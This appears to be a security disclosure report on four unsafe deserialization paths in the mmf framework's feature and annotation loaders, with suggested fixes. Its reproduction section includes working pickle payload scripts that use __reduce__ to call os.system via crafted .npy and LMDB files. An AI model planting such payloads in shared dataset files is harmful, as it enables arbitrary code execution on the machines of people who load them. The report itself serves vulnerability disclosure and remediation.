# Title
Triple Unsafe Deserialization (CWE-502) in facebookresearch/mmf — numpy.load, torch.load, AND pickle.loads in Feature Loading Pipeline

# Product
Open Source — https://github.com/facebookresearch/mmf (~5.6K stars, 923 forks)

# Description
The file `mmf/datasets/databases/readers/feature_readers.py` in facebookresearch/mmf (Multi-Modal Framework) contains **three separate unsafe deserialization paths** in its feature loading pipeline. While torch.load has received widespread security attention (ZDI-26-793 to 809), the other two vectors — numpy.load with allow_pickle and direct pickle.loads from LMDB — are routinely missed by security audits.

## Vulnerability 1 — numpy.load with allow_pickle=True (novel vector)

In `load_feat()`:
```python
def load_feat(feat_path, convert_to_tensor=False):
    with PathManager.open(feat_path, "rb") as f:
        if feat_path.endswith("npy"):
            feat = np.load(f, allow_pickle=True)
```

numpy.load with allow_pickle=True deserializes pickled Python objects from .npy files, enabling arbitrary code execution via crafted feature files. Since numpy 1.16.3 (2019), the default is allow_pickle=False — this code EXPLICITLY re-enables the unsafe behavior.

This is the same CWE-502 class as torch.load, but through a different library that security audits typically overlook.

## Vulnerability 2 — torch.load without weights_only

In the same `load_feat()`:
```python
        elif feat_path.endswith("pth"):
            feat = torch.load(f, map_location=torch.device("cpu"))
```

Standard torch.load without weights_only=True, same class as ZDI-26-907/908.

## Vulnerability 3 — Direct pickle.loads from LMDB (novel vector)

In `LMDBFeatureReader`:
```python
pickle.loads(txn.get(b"keys"))
pickle.loads(txn.get(self.image_ids[img_id_idx]))
```

This directly deserializes data from LMDB databases using Python's pickle module with zero validation. A malicious LMDB database (e.g., distributed as a "pre-extracted features" package) executes arbitrary code when any feature is read.

This is the most dangerous vector because:
- pickle.loads is the raw deserialization primitive with no safety mechanisms
- LMDB databases are commonly shared as pre-processed dataset packages
- No integrity verification (hash, signature) is performed
- Nobody audits LMDB contents for pickle injection

## Additional instance — annotation_database.py

A fourth deserialization path exists in `mmf/datasets/databases/annotation_database.py`:
```python
self.db = np.load(f, allow_pickle=True)
```

This loads annotation databases (dataset labels, metadata) from config-supplied paths with unsafe numpy deserialization.

# Impact
mmf is Meta's Multi-Modal Framework used for research in visual question answering, image captioning, and multi-modal AI. Researchers commonly download and share:
- Pre-extracted feature files (.npy, .pth)
- LMDB feature databases
- Annotation databases (.npy)

A malicious feature package, LMDB database, or annotation file distributed through any channel (HuggingFace Hub, research mirrors, shared drives, tutorials) executes arbitrary code on any machine that loads it through mmf.

The triple-vector nature means ALL three common dataset file formats in mmf (.npy, .pth, .lmdb) are attack surfaces.

# Steps to Reproduce

## Via numpy.load (Vulnerability 1):
```python
import numpy as np, os, pickle

class Payload:
    def __reduce__(self):
        return (os.system, ("echo NUMPY_PWNED > /tmp/pwned",))

np.save("malicious.npy", np.array([Payload()], dtype=object), allow_pickle=True)
# When mmf loads: np.load("malicious.npy", allow_pickle=True) → code execution
```

## Via pickle.loads from LMDB (Vulnerability 3):
```python
import lmdb, pickle, os

class Payload:
    def __reduce__(self):
        return (os.system, ("echo LMDB_PWNED > /tmp/pwned",))

env = lmdb.open("malicious_features.lmdb", map_size=1024*1024)
with env.begin(write=True) as txn:
    txn.put(b"keys", pickle.dumps(Payload()))
# When mmf reads features from this LMDB → code execution
```

# Fix
1. numpy.load: Change to `np.load(f, allow_pickle=False)` or use `np.load(f)` (default is safe since numpy 1.16.3)
2. torch.load: Add `weights_only=True`
3. pickle.loads from LMDB: Use `json.loads()` for string keys, or implement a safe deserialization wrapper with an allowlist of types

# References
- CWE-502: Deserialization of Untrusted Data
- ZDI-26-907/908 (Detectron2, same class): CVSS 7.8
- numpy security advisory on allow_pickle: https://numpy.org/doc/stable/release/1.16.3-notes.html
- Note: This report covers vectors (numpy.load, pickle.loads) that are NOT covered by existing torch.load advisories
